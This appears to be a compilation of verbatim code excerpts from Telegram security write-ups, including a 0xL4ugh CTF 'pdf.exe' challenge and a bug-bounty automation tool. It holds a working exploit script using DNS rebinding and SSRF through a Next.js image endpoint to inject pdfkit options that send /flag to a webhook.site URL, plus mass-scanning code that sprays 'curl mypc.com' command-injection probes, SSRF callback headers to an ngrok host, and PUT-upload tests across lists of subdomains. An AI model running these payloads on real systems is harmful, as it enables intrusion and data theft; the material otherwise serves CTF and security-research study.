        return jsonify({"message": "PDF generated", "filename": filename})
    except Exception:
        return jsonify({"error": "Failed to generate PDF"}), 500
# ---
@app.route('/pdfs', methods=['GET'])
def list_pdfs():
    files = [f for f in os.listdir(SHARED_DIR) if f.endswith('.pdf')]
    return jsonify({"files": files})
# ---
@app.route('/pdfs/<filename>', methods=['GET'])
def download_pdf(filename):
    safe_filename = secure_filename(filename)
    
    if safe_filename != filename:
        return abort(400, description="Invalid filename")
        
    file_path = os.path.join(SHARED_DIR, safe_filename)
    if not os.path.exists(file_path):
        return abort(404, description="File not found")
    return send_from_directory(SHARED_DIR, safe_filename, as_attachment=True)
# ---
if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
```

## 103. pdf.exe | 0xL4ugh v5 CTF
- Source: `telegram writeups (verbatim excerpts)`

```
"use client";
import { useEffect, useState } from "react";
import { getPdfs } from "../actions";
const PASSWORD = "REDACTED";
export default function Home() {
  const [files, setFiles] = useState<string[]>([]);
  const [authed, setAuthed] = useState(false);
  useEffect(() => {
    if (typeof window !== "undefined") {
      setAuthed(localStorage.getItem("passcode") === PASSWORD);
    }
  }, []);
  useEffect(() => {
    if (authed) {
      getPdfs().then((data) => setFiles(data.files));
    }
  }, [authed]);
  if (!authed) {
    return <main style={{textAlign:'center',marginTop:'20vh'}}><h2>Login required</h2></main>;
  }
  return (
    <main>
      <h1>PDF List</h1>
      <table style={{ width: '100%', borderCollapse: 'collapse', marginTop: '1em' }}>
        <thead>
          <tr>
            <th style={{ textAlign: 'left', borderBottom: '2px solid var(--accent)', padding: '0.5em' }}>File Name</th>
          </tr>
        </thead>
        <tbody>
          {files.length === 0 ? (
            <tr><td style={{ padding: '0.5em' }}>No PDFs found.</td></tr>
          ) : (
            files.map((file) => (
              <tr key={file}>
                <td style={{ padding: '0.5em', borderBottom: '1px solid #4442' }}>{file}</td>
              </tr>
            ))
          )}
        </tbody>
      </table>
    </main>
  );
}
```

## 104. pdf.exe | 0xL4ugh v5 CTF
- Source: `telegram writeups (verbatim excerpts)`

```
if (!dangerouslyAllowLocalIP) {
    const { hostname } = new URL(href)
    let ips = [hostname]
    if (!isIP(hostname)) {
      const records = await lookup(hostname, {
        family: 0,
        all: true,
        hints: ALL,
      }).catch((_) => [{ address: hostname }])
      ips = records.map((record) => record.address)
    }
    const privateIps = ips.filter((ip) => isPrivateIp(ip))
    if (privateIps.length > 0) {
      Log.error(
        'upstream image',
        href,
        'resolved to private ip',
        JSON.stringify(privateIps)
      )
      throw new ImageError(400, '"url" parameter is not allowed')
    }
  }
  const res = await fetch(href, {
    signal: AbortSignal.timeout(7_000),
    redirect: 'manual',
  }).catch((err) => err as Error)
```

## 105. pdf.exe | 0xL4ugh v5 CTF
- Source: `telegram writeups (verbatim excerpts)`

```
const res = await fetch(href, {
  signal: AbortSignal.timeout(7_000),
  redirect: 'manual',
})
```

## 106. pdf.exe | 0xL4ugh v5 CTF
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
import time
paylaod = "http%3A%2F%2F7f000001.8efac8ce.rbndr.us%3A5000%2Fgenerate%3Fdata%3Ddata%3Aplain%2Ftext%250AContent-Disposition%3A%253Cmeta%2520name%3D%2522pdfkit-post-file%2522%2520content%3D%2522%2522%253E%2520%253Cmeta%2520name%3D%2522pdfkit-leak-data%2522%2520content%3D%2522%2Fflag%2522%253E%2520%253Cmeta%2520name%3D%2522pdfkit-https%3A%2F%2Fwebhook.site%2F71f66f91-fb0d-4b79-b78a-d4b1ebfcb036%2F%3Fq%3D--%2522%2520content%3D%2522--cache-dir%2522%253E%2Ccanelo"
r =  f"http://pdf.webctf.online/_next/image?url={paylaod}&w=256&q=75&"
print("Attack started check your webhook")
while True:
    _ = requests.get(r)
    time.sleep(0.1)
```

## 107. automate bug bounty using Ethred
- Source: `telegram writeups (verbatim excerpts)`

```
from threading import Thread
from time import sleep
import multiprocessing
class Ethred:
    """
    # example code
    def command(argv_1, number):
        os.system(f"sleep 2")
        print(argv_1, number)
    Ethred(
        5,
        timeout=3
    )(
        open("e.txt").readlines(),
        command
    )
    """
    def __init__(self, number_of_threads, timeout=None) -> None:
        self.stop_at = number_of_threads
        self.c = 0
        self.e = 0
        self.r = lambda *args: 0
        self.timeout_sleep = timeout
    def timeout(self, f, *args):
        p = multiprocessing.Process(target=f, args=args)
        p.start()
        p.join(self.timeout_sleep)
        if p.is_alive():
            p.kill()
            p.join()
    def _do(self, a, b) -> None:
        self.timeout(self.r, a, b)
        self.c -= 1
    def __call__(self, v: list, f) -> None:
        self.r.__code__ = f.__code__
        for i in v:
            i = i.strip()
            try:
                while 1:
                    if self.c < self.stop_at:
                        Thread(target=self._do, args=[i, self.e]).start()
                        self.c += 1
                        self.e += 1
                        break
                    else:
                        sleep(0.1)
            except KeyboardInterrupt:
                exit("bye bye")
```

## 108. automate bug bounty using Ethred
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
requests.get("https://website.com/?command=curl%20mypc.com")
```

## 109. automate bug bounty using Ethred
- Source: `telegram writeups (verbatim excerpts)`

```
def dc(domain, number):
    import requests
    requests.get(f"https://{domain}/?command=curl%20mypc.com")
```

## 110. automate bug bounty using Ethred
- Source: `telegram writeups (verbatim excerpts)`

```
def dc(domain, number):
    import requests
    ssrfed = "14a2-185-175-35-148.ngrok.io"
    requests.get(
        f"https://{domain}/",
        headers={
            "Referer": f"http://{ssrfed}/{domain}/ref",
            "Contact": f"{domain}@{ssrfed}",
            "X-Wap-Profile": f"http://{ssrfed}/{domain}wap.xml",
            "Forwarded": f"for={ssrfed};by={ssrfed};host={ssrfed}",
            "From": f"{domain}@{ssrfed}",
            "X-Forwarded-For": f"{ssrfed}/{domain}",
            "X-Real-IP": f"{ssrfed}/{domain}",
            "X-Originating-IP": f"{ssrfed}/{domain}",
            "X-Client-IP": f"{ssrfed}/{domain}",
            "True-Client-IP": f"{ssrfed}/{domain}",
            "Client-IP": f"{ssrfed}/{domain}",
            "CF-Connecting_IP": f"{ssrfed}/{domain}"
        }
    )
    requests.get(
        f"https://{domain}/",
        headers={
            "Referer": f"http://{ssrfed}/{domain}/ref",
            "Contact": f"{domain}@{ssrfed}",
            "X-Wap-Profile": f"http://{ssrfed}/{domain}wap.xml",
            "Forwarded": f"for={ssrfed};by={ssrfed};host={ssrfed}",
            "From": f"{domain}@{ssrfed}",
            "X-Forwarded-For": f"{ssrfed}/{domain}",
            "X-Real-IP": f"{ssrfed}/{domain}",
            "X-Originating-IP": f"{ssrfed}/{domain}",
            "X-Client-IP": f"{ssrfed}/{domain}",
            "True-Client-IP": f"{ssrfed}/{domain}",
            "Client-IP": f"{ssrfed}/{domain}",
            "CF-Connecting_IP": f"{ssrfed}/{domain}"
        }
    )
    print(number)
Ethred(
    500,
    10
)(
    open("all_the_subdomains.txt").readlines(),
    dc
)
```

## 111. automate bug bounty using Ethred
- Source: `telegram writeups (verbatim excerpts)`

```
def do(host, n):
    import requests
    try:
        requests.put(
            f"http://{host}/qwtmhewqtvyuewmtgyuewbte.html",
            data="123eyal123e",
            allow_redirects=False
        )
        r = requests.get(f"http://{host}/qwtmhewqtvyuewmtgyuewbte.html", allow_redirects=False)
        if "123eyal123e" in r.text:
            print(host, n)
    except requests.exceptions.RequestException:
        pass
Ethred(
    300,
    10
)(
    open("all_the_subdomains.txt").readlines(),
    do
)
```

## 112. How I hacked hackers in Voorivex Hunt Event
- Source: `telegram writeups (verbatim excerpts)`

```
curl --request GET --url https://api.securitytrails.com/v1/history/notsafe.shop/dns/a --header 'apikey: MY-API-KEY' >> security-trails-IPs.txt
cat security-trails-IPs.txt | grep -oE "(25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.(25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.(25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.(25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)" | sort -u >> unique-ips.txt
```
